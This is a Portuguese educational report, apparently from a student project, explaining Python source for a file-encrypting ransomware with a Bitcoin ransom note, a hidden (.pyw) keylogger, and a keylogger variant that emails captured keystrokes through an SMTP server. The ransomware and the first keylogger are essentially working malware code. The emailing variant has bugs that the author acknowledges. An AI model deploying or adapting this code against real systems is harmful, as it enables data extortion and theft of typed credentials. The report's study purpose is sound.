Relatório técnico – Simulação de Ransomware e Keylogger utilizando Python
Projeto prático de cibersegurança | Análise de malware | Python
1. Introdução
Este projeto teve como objetivo desenvolver duas simulações de comportamentos maliciosos utilizando a linguagem de programação Python: um Ransomware Simulado e um Keylogger Simulado.

O desenvolvimento dessas aplicações permitiu explorar, em ambiente controlado, duas categorias de ameaças frequentemente encontradas no cenário da segurança da informação.

O primeiro experimento consistiu na criação de um programa capaz de criptografar arquivos de texto armazenados em um diretório específico, gerar uma chave criptográfica e produzir uma mensagem simulando uma exigência de resgate. Posteriormente, foi desenvolvido um segundo script responsável por descriptografar os arquivos e restaurar seu conteúdo original.

O segundo experimento consistiu na implementação de um programa de captura de teclas, conhecido como Keylogger, utilizando a biblioteca pynput. O objetivo foi compreender como esse tipo de ferramenta consegue monitorar eventos do teclado e registrar as informações digitadas em um arquivo de texto. Em uma etapa posterior, foi desenvolvido um segundo script com a proposta de encaminhar os registros por e-mail.

As duas atividades foram realizadas com finalidade educacional, buscando compreender o funcionamento dessas ameaças, identificar seus mecanismos técnicos e estudar possíveis formas de prevenção e detecção.

2. Primeiro experimento – Ransomware Simulado
2.1. Objetivo
O objetivo desta etapa foi desenvolver uma aplicação em Python capaz de reproduzir algumas características fundamentais do comportamento de um ransomware.

Um ransomware é um tipo de malware que impede o acesso aos arquivos ou sistemas de uma vítima, geralmente por meio de criptografia, e exige algum tipo de pagamento para supostamente devolver o acesso aos dados.

Para simular esse comportamento, foram criados alguns arquivos .txt dentro de uma pasta denominada test_files.

O programa foi desenvolvido para:
1. Gerar uma chave criptográfica.
2. Armazenar essa chave em um arquivo chamado chave.key.
3. Localizar os arquivos existentes na pasta test_files.
4. Criptografar o conteúdo dos arquivos encontrados.
5. Criar um arquivo de texto contendo uma mensagem simulada de resgate.
6. Disponibilizar um segundo script para descriptografar os arquivos utilizando a chave original.
```
Projeto_Ransomware/
│
├── ransomware.py
├── descriptografar.py
├── chave.key
├── Leia isso.txt
│
└── test_files/
    ├── arquivo1.txt
    ├── arquivo2.txt
    └── arquivo3.txt
```
O diretório test_files foi utilizado para armazenar os arquivos de teste submetidos ao processo de criptografia.

2.3. Bibliotecas utilizadas
Foram utilizadas duas bibliotecas principais:

- cryptography.fernet:	Realizar a criptografia e descriptografia dos arquivos.
- os:	Interagir com o sistema operacional e percorrer diretórios.
  
A biblioteca cryptography disponibiliza mecanismos criptográficos para aplicações Python. Dentro dela, a classe Fernet implementa criptografia simétrica autenticada.

Isso significa que a mesma chave utilizada para criptografar os dados é necessária para descriptografá-los. Além disso, o mecanismo verifica a integridade e autenticidade dos dados durante a descriptografia.

3. Análise detalhada do código do Ransomware
3.1. Importação das bibliotecas
Código:
```python
from cryptography.fernet import Fernetimport os
```

Explicação:
- from cryptography.fernet import Fernet: importa a classe Fernet, responsável pelas operações criptográficas.
- import os: importa a biblioteca responsável por fornecer funcionalidades de interação com o sistema operacional.
A utilização dessas bibliotecas permite que o programa trabalhe com arquivos armazenados no computador e realize operações de criptografia sobre seus conteúdos.

3.2. Geração da chave criptográfica
Código:
```python
#1. Gerar uma chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
```

Explicação linha por linha:
- def gerar_chave():: define uma função chamada gerar_chave, responsável por criar uma chave criptográfica.
- chave = Fernet.generate_key(): utiliza a biblioteca Fernet para gerar uma chave aleatória e segura.
- with open("chave.key", "wb") as chave_file:: abre ou cria o arquivo chave.key no modo de escrita binária (wb).
- chave_file.write(chave): grava a chave gerada dentro do arquivo.

Funcionamento:

A chave é um elemento fundamental para o funcionamento da aplicação. Ela permite que os arquivos criptografados sejam posteriormente recuperados.

O modo wb é utilizado porque a chave é armazenada em formato binário, e não como um texto convencional.

Um ponto importante é que cada execução da função gera uma nova chave. Portanto, executar novamente o programa de criptografia pode substituir a chave anterior e impedir a recuperação dos arquivos já criptografados com ela.

3.3. Carregamento da chave
Código:
```python
#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()
```

Explicação:

- def carregar_chave():: cria uma função responsável por recuperar a chave armazenada.
- open("chave.key", "rb"): abre o arquivo em modo de leitura binária (rb).
- .read(): realiza a leitura de todo o conteúdo do arquivo.
- return: devolve a chave para a parte do programa que solicitou sua leitura.
Essa função permite reutilizar a chave gerada anteriormente, evitando a necessidade de gerar uma nova chave durante o processo de descriptografia.

Observação técnica: seria recomendável utilizar with open(...) também nessa função, garantindo o fechamento automático do arquivo após a leitura.

3.4. Criptografia dos arquivos
Código:
```python
#3. Criptografar em um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)
```


Explicação linha por linha:
- def criptografar_arquivo(arquivo, chave):: define uma função que recebe dois parâmetros: o caminho do arquivo que será processado e a chave criptográfica.
- f = Fernet(chave): cria um objeto Fernet utilizando a chave fornecida.
- with open(arquivo, "rb") as file:: abre o arquivo em modo de leitura binária.
- dados = file.read(): lê todo o conteúdo do arquivo e armazena os dados na variável dados.
- dados_encriptados = f.encrypt(dados): aplica a criptografia ao conteúdo utilizando o mecanismo Fernet.
- with open(arquivo, "wb") as file:: abre o mesmo arquivo em modo de escrita binária.
- file.write(dados_encriptados): grava o conteúdo criptografado no arquivo.
Funcionamento técnico:

O programa realiza a leitura do conteúdo original, processa os dados por meio do algoritmo criptográfico e grava o resultado no arquivo.

O Fernet utiliza AES-128 no modo CBC, com autenticação HMAC-SHA256. Isso garante confidencialidade e permite identificar alterações nos dados criptografados.

Uma característica importante é que o arquivo mantém seu nome e sua extensão original. Portanto, um arquivo chamado arquivo1.txt continua com esse nome, embora seu conteúdo deixe de ser legível como texto convencional.

3.5. Localização dos arquivos para criptografia
Código:
```python
#4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista =[]
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista
```


Explicação linha por linha:
- def encontrar_arquivos(diretorio):: define uma função que recebe como parâmetro o diretório que será analisado.
- lista = []: cria uma lista vazia que armazenará os caminhos dos arquivos encontrados.
- for raiz, _, arquivos in os.walk(diretorio):: utiliza os.walk() para percorrer o diretório e seus subdiretórios.
  - raiz: representa o caminho do diretório atual.
  - _: recebe a lista de subdiretórios, mas não é utilizada.
  - arquivos: contém os nomes dos arquivos encontrados.
- for nome in arquivos:: percorre individualmente os arquivos encontrados.
- caminho = os.path.join(raiz, nome): combina o caminho do diretório com o nome do arquivo.
- if nome != "ransoware.py" and not nome.endswith(".key"):: estabelece duas condições para excluir determinados arquivos da lista.
- lista.append(caminho): adiciona o caminho do arquivo à lista.
- return lista: retorna todos os caminhos encontrados.
Funcionamento:

Essa função automatiza a localização dos arquivos existentes no diretório informado.

O uso de os.walk() permite percorrer não apenas a pasta principal, mas também suas subpastas.

No experimento, o diretório utilizado foi test_files, restringindo o escopo da simulação aos arquivos criados para o teste.

3.6. Criação da mensagem de resgate
Código:
#5. Mensagem de resgate

```python
# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("Leia isso.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para endereço x e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para voce recuperar os seus dados")
```

Explicação:
- def criar_mensagem_resgate():: define uma função responsável por gerar a mensagem.
- with open("Leia isso.txt", "w") as f:: cria ou sobrescreve um arquivo de texto chamado Leia isso.txt.
- f.write(...): grava as mensagens dentro do arquivo.
- \n: representa uma quebra de linha.

Funcionamento:

A mensagem simula o comportamento de um ransomware real, que normalmente apresenta uma notificação informando que os arquivos foram criptografados e exige um pagamento para supostamente fornecer a chave de recuperação.

No experimento, o texto menciona uma transferência de Bitcoin como forma de simular uma exigência de resgate.

É importante destacar que essa mensagem é apenas demonstrativa. O programa não realiza transações financeiras nem possui qualquer mecanismo de pagamento ou comunicação com criminosos.

3.7. Função principal
Código:
```python
#6. Execução Principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__=="__main__":
    main()
```

Explicação linha por linha:
- def main():: define a função principal do programa.
- gerar_chave(): executa a geração e o armazenamento da chave criptográfica.
- chave = carregar_chave(): recupera a chave que acabou de ser armazenada.
- arquivos = encontrar_arquivos("test_files"): localiza os arquivos presentes no diretório de teste.
- for arquivo in arquivos:: percorre individualmente todos os arquivos encontrados.
- criptografar_arquivo(arquivo, chave): executa a criptografia de cada arquivo.
- criar_mensagem_resgate(): gera o arquivo com a mensagem simulada.
- print(...): exibe uma mensagem informando que a execução terminou.
A condição:
```python
if __name__ == "__main__":
    main()
```

determina que a função principal será executada quando o arquivo Python for iniciado diretamente.

Isso evita que a execução principal aconteça automaticamente quando o script for importado por outro programa.

3.8. Fluxo de execução do Ransomware

O funcionamento geral pode ser representado da seguinte maneira:
Início da execução --> Geração e armazenamento da chave criptográfica --> Localização dos arquivos em test_files --> Criptografia dos arquivos encontrados --> Criação da mensagem de resgate --> Fim da simulação


3.9. Código de descriptografia dos arquivos
Após desenvolver o script responsável pela criptografia, foi criado um segundo programa com a finalidade de recuperar os arquivos originais.

Essa etapa é essencial para demonstrar a reversibilidade da criptografia simétrica e comprovar que os arquivos podem ser restaurados quando a chave correta está disponível.
Importação das bibliotecas
```python
from cryptography.fernet import Fernet
import os
```


As bibliotecas são as mesmas utilizadas no primeiro script:
- Fernet: responsável pela descriptografia.
- os: utilizado para percorrer os diretórios e localizar os arquivos.
Carregamento da chave
```python
def carregar_chave():
    return open("chave.key", "rb").read()
```


Essa função recupera a chave armazenada no arquivo chave.key.

A chave precisa ser exatamente a mesma utilizada durante a criptografia. Caso seja utilizada uma chave diferente, o Fernet não conseguirá validar e descriptografar os dados.

Descriptografia dos arquivos
Código:
```python
def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)
```

Explicação linha por linha:
- def descriptografar_arquivo(arquivo,chave):: define a função responsável por recuperar o conteúdo original de um arquivo.
- f = Fernet(chave): inicializa o mecanismo criptográfico utilizando a chave fornecida.
- with open(arquivo, "rb") as file:: abre o arquivo criptografado em modo de leitura binária.
- dados = file.read(): lê o conteúdo criptografado.
- dados_descriptografados = f.decrypt(dados): realiza a descriptografia e verifica a autenticidade dos dados.
- with open(arquivo, "wb") as file:: abre o arquivo em modo de escrita binária.
- file.write(dados_descriptografados): grava o conteúdo original recuperado.

O processo é semelhante ao da criptografia, porém utiliza o método decrypt() em vez de encrypt().
Localização dos arquivos
```python
def encontrar_arquivos(diretorio):
    lista =[]
    for raiz, _, arquivos in os.walk(diretorio):
         for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                    lista.append(caminho)
    return lista
```


Essa função repete a lógica utilizada no primeiro script.

Ela percorre o diretório test_files, identifica os arquivos e retorna seus caminhos em uma lista.

Dessa maneira, o programa consegue processar os arquivos encontrados sem precisar informar individualmente cada nome.
Função principal da descriptografia
```python
def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
    print("arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()
```

Explicação:
1. chave = carregar_chave(): carrega a chave criptográfica original.
2. arquivos = encontrar_arquivos("test_files"): localiza os arquivos que serão restaurados.
3. for arquivo in arquivos:: percorre a lista de arquivos.
4. descriptografar_arquivo(arquivo, chave): recupera o conteúdo original de cada arquivo.
5. print(...): informa que o processo terminou.
6. if __name__ == "__main__":: inicia a função principal quando o script é executado diretamente.

3.10. Resultado esperado do experimento
Após a execução do primeiro script, os arquivos de texto presentes em test_files passam a apresentar conteúdo criptografado, deixando de ser legíveis normalmente.

O programa também cria dois elementos importantes:
- chave.key: armazena a chave necessária para a recuperação.
- Leia isso.txt: contém a mensagem simulada de resgate.
Após a execução do segundo script, os arquivos voltam a apresentar seu conteúdo original.

3.11. Limitações técnicas e observações de segurança
Embora o experimento reproduza características básicas de um ransomware, existem algumas limitações importantes:
- A criptografia é realizada somente nos arquivos localizados no diretório definido.
- O programa não possui persistência no sistema operacional.
- Não existe comunicação com um servidor externo.
- A chave é armazenada localmente, o que facilita a recuperação dos arquivos.
- Não existe mecanismo de pagamento ou gerenciamento de vítimas.
- Não há tratamento de erros para arquivos que já estejam criptografados ou que não possam ser acessados.
Um detalhe especialmente importante é que a função gerar_chave() substitui a chave existente sempre que o primeiro script é executado novamente. Isso pode inviabilizar a recuperação de arquivos criptografados anteriormente.

Em um ambiente real, a perda da chave pode resultar em perda permanente dos dados. Por isso, o gerenciamento seguro das chaves e a manutenção de backups são aspectos fundamentais da proteção contra ransomware.

4. Segundo experimento – Keylogger Simulado
   
4.1. Objetivo
O segundo experimento teve como objetivo estudar o funcionamento de um Keylogger, uma categoria de software capaz de registrar eventos de teclado.

Um Keylogger pode capturar informações digitadas pelo usuário, incluindo textos, comandos e, dependendo de sua implementação e permissões, informações potencialmente sensíveis.

Esse tipo de ameaça pode ser utilizado por criminosos para obter credenciais de acesso, informações pessoais e outros dados confidenciais.

Para compreender seu funcionamento, foi desenvolvido um programa em Python utilizando a biblioteca pynput.

O projeto foi dividido em duas etapas:
1. Criação de um programa para registrar eventos do teclado em um arquivo .txt.
2. Desenvolvimento de uma segunda versão experimental com a proposta de encaminhar registros por e-mail.

4.2. Bibliotecas utilizadas

- pynput:	Monitoramento de eventos do teclado.
- smtplib:	Comunicação com servidores SMTP para envio de e-mails.
- email.mime.text: Construção de mensagens de e-mail em formato textual.
- threading:	Disponibilização de mecanismos de execução em threads e agendamento.

A biblioteca pynput permite monitorar eventos de dispositivos de entrada, como teclado e mouse.

Já smtplib implementa recursos de comunicação com servidores SMTP, protocolo utilizado para transmissão de mensagens de e-mail.

5. Análise detalhada do código do Keylogger
5.1. Importação da biblioteca
Código:
```python
from pynput import keyboard
```

Explicação:

O comando importa o módulo keyboard da biblioteca pynput.

Esse módulo disponibiliza funcionalidades para identificar eventos de teclado, como:
- Pressionamento de teclas.
- Identificação de teclas especiais.
- Monitoramento de eventos.
- Execução de funções associadas aos eventos do teclado.

No projeto, essa biblioteca foi utilizada para estudar como um programa pode receber notificações quando uma tecla é pressionada.

5.2. Definição das teclas ignoradas
Código:
```python
IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd,
}
```

Explicação:

Foi criada uma estrutura do tipo set (conjunto), chamada IGNORAR.

Um conjunto é uma estrutura de dados que permite armazenar elementos sem repetições.

Nesse caso, foram adicionadas teclas especiais que não deveriam ser registradas como caracteres convencionais.

Exemplos:
- shift: tecla utilizada para produzir letras maiúsculas e outros caracteres.
- ctrl_l e ctrl_r: identificam as teclas Control esquerda e direita.
- alt_l e alt_r: identificam as teclas Alt.
- caps_lock: ativa ou desativa a utilização de letras maiúsculas.
- cmd: representa a tecla de comando em sistemas compatíveis.

A utilização dessa estrutura permite identificar teclas que não representam caracteres convencionais.

5.3. Função de tratamento dos eventos
Código original:
```python
def on_press(key):
    try:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
```


Explicação:
- def on_press(key):: define uma função chamada on_press, que recebe como argumento a tecla identificada pelo evento.
- try:: inicia um bloco de tratamento de exceções.
- open("log.txt", "a", encoding="utf-8"): abre o arquivo log.txt no modo de adição.
- encoding="utf-8": define a codificação utilizada para armazenar os caracteres.
- f.write(key.char): grava o caractere correspondente à tecla no arquivo.
O modo "a" significa append, ou seja, os novos registros são adicionados ao final do arquivo, sem apagar o conteúdo anterior.

O atributo key.char permite acessar a representação textual de teclas convencionais, como letras, números e alguns símbolos.

5.4. Tratamento de teclas especiais
Código:
```python
except AttributeError:
    with open("log.txt", "a", encoding="utf-8") as f:
        if key == keyboard.Key.space:
            f.write(" ")
        elif key == keyboard.Key.enter:
            f.write("\n")
        elif key == keyboard.Key.tab:
            f.write("\t")
        elif key == keyboard.Key.backspace:
            f.write(" ")
        elif key == keyboard.Key.esc:
            f.write(" [ESC] ")
        elif key in IGNORAR:
            pass
        else:
            f.write(f"[{key}]")
```


Explicação:

O bloco except AttributeError é responsável por tratar situações nas quais o atributo key.char não está disponível.

Isso acontece principalmente quando o programa recebe eventos de teclas especiais.

A partir desse ponto, o código utiliza uma sequência de condições para identificar cada tecla.

- key == keyboard.Key.space	Identifica a barra de espaço.
- key == keyboard.Key.enter	Identifica a tecla Enter.
- key == keyboard.Key.tab	Identifica a tecla Tab.
- key == keyboard.Key.backspace	Identifica a tecla Backspace.
- key == keyboard.Key.esc	Identifica a tecla Esc.
- key in IGNORAR	Verifica se a tecla pertence ao conjunto de teclas ignoradas.
- pass	Não executa nenhuma operação naquele caso.
- "f""[{key}]"""	Representa outras teclas especiais em formato textual.

Alguns detalhes merecem atenção:
- "\n" representa uma quebra de linha.
- "\t" representa uma tabulação.
- " " representa um espaço em branco.
- pass é uma instrução utilizada para indicar que nenhuma ação será executada.

Limitação importante: o tratamento de Backspace grava um espaço em branco, mas não remove o caractere anteriormente registrado. Portanto, o arquivo não representa necessariamente o texto final digitado pelo usuário. Ele registra uma sequência aproximada dos eventos.

5.5. Inicialização do monitoramento
Código:
```python
with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

Explicação:
- keyboard.Listener(...): cria um listener responsável por receber eventos do teclado.
- on_press=on_press: associa a função criada anteriormente aos eventos de pressionamento.
- with: administra o ciclo de vida do listener.
- listener.join(): mantém a execução aguardando o término do listener.

O método join() impede que o programa encerre imediatamente após a inicialização do monitoramento.

5.6. Utilização da extensão .pyw

O arquivo foi salvo com o nome:
keylogger.pyw


No Windows, a extensão .pyw permite executar scripts Python utilizando o interpretador sem abrir uma janela de console convencional, quando associada à instalação padrão do Python.

Isso significa que o usuário pode não visualizar uma janela de terminal durante a execução.

Entretanto, é importante diferenciar ausência de console de invisibilidade completa: o processo continua existindo e pode ser identificado por ferramentas de gerenciamento de processos e segurança.

Essa característica foi estudada para compreender como determinados programas maliciosos tentam reduzir sua visibilidade para o usuário.

6. Segunda etapa do Keylogger – Simulação de envio por e-mail

6.1. Objetivo
Após desenvolver o primeiro programa de registro de eventos do teclado, foi iniciada uma segunda etapa experimental, com a proposta de estudar como informações armazenadas em memória poderiam ser encaminhadas por meio de um servidor de e-mail.

A ideia era simular uma característica encontrada em determinadas ameaças: a transferência de informações coletadas para um destino externo.

Para isso, foram utilizadas bibliotecas responsáveis pela comunicação SMTP, construção de mensagens e agendamento de tarefas.

É importante ressaltar que o código apresentado possui erros de implementação e, portanto, não deve ser considerado uma versão funcional de envio automático. A análise abaixo identifica esses problemas sem transformá-lo em um mecanismo operacional de coleta e transmissão de dados digitados.

```python
from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "emailorigem@teste.com"
EMAIL_DESTINO = "emaildestino@teste.com"
SENHA_PASSWORD_GOOGLE = "senha senha senha senha"

def enviar_email():
    global log
    if log:
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['from'] = EMAIL_ORIGEM
        msg['to'] = EMAIL_DESTINO
        
        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
        
        log = ""
    
    #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass #Ignorar control, shift,etc...

#Iniciar o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()

```



